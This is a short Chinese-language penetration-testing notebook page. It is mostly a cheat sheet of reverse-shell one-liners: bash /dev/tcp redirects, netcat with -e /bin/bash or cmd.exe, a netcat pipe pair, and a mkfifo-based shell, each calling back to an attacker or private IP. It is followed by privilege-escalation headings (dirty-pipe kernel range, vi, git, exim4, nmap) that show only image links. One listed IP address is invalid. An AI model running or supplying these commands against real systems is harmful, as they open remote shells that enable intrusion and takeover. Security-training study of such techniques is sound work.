---
title: "渗透小计"
slug: zz7e0a9mo51m21px
doc_id: 293179316
category: "渗透"
path: "渗透"
created: 2026-11-25 03:33
updated: 2026-11-27 02:21
words: 1071
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/zz7e0a9mo51m21px
---
# 反弹shell
```java
## 第一种
bash -i >& /dev/tcp/<攻击者IP>/<端口号> 0>&1
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1
bash -i >& /dev/tcp/192.168.11.129/6666 0>&1
## 第二种
nc -e /bin/bash 192.168.178.142 9999
## 如果linux中nc没有-e参数
nc x.x.x.x 4444 | /bin/bash | nc x.x.x.x 5555 #从4444端口获取到命令，bash 运行后将命令执行结果返回 5555 端口，攻击者主机上也是打开两个终端分别执行监听。
## 第三种
nc -c /bin/bash x.x.x.x 4444
## 第四种
/bin/sh | nc x.x.x.x 4444
## 第五种
whois -h x.x.x.x -p 9999 whoami #但是反弹的shell只能执行后面带的命令
## 第六种
nc.exe <攻击者IP> <端口号> -e cmd.exe


bash -c 'bash -i >& /dev/tcp/192.168.178.142/9999 0>&1'

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.478.142 9999 >/tmp/f

```





# 提权
## dirty-pipe
**范围是 **`**5.8 <= Linux内核版本 <5.16.11 / 5.15.25 / 5.10.102**`![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1795577912300-0f00215f-1f56-41cf-9172-67c877261b26.png)



## vi
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1795589354116-e7f3d50a-0f0e-4b70-971c-cf9127b11932.png)





## git
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1795589675783-183b9b10-814f-4ad9-b3ab-29d103b0554c.png)



## exim4
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1795597706496-af3b91c7-a939-415b-b33a-2886ab010538.png)



## namp
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1795746106035-2c2e556a-eead-4f89-9953-b0b3392d1d78.png)
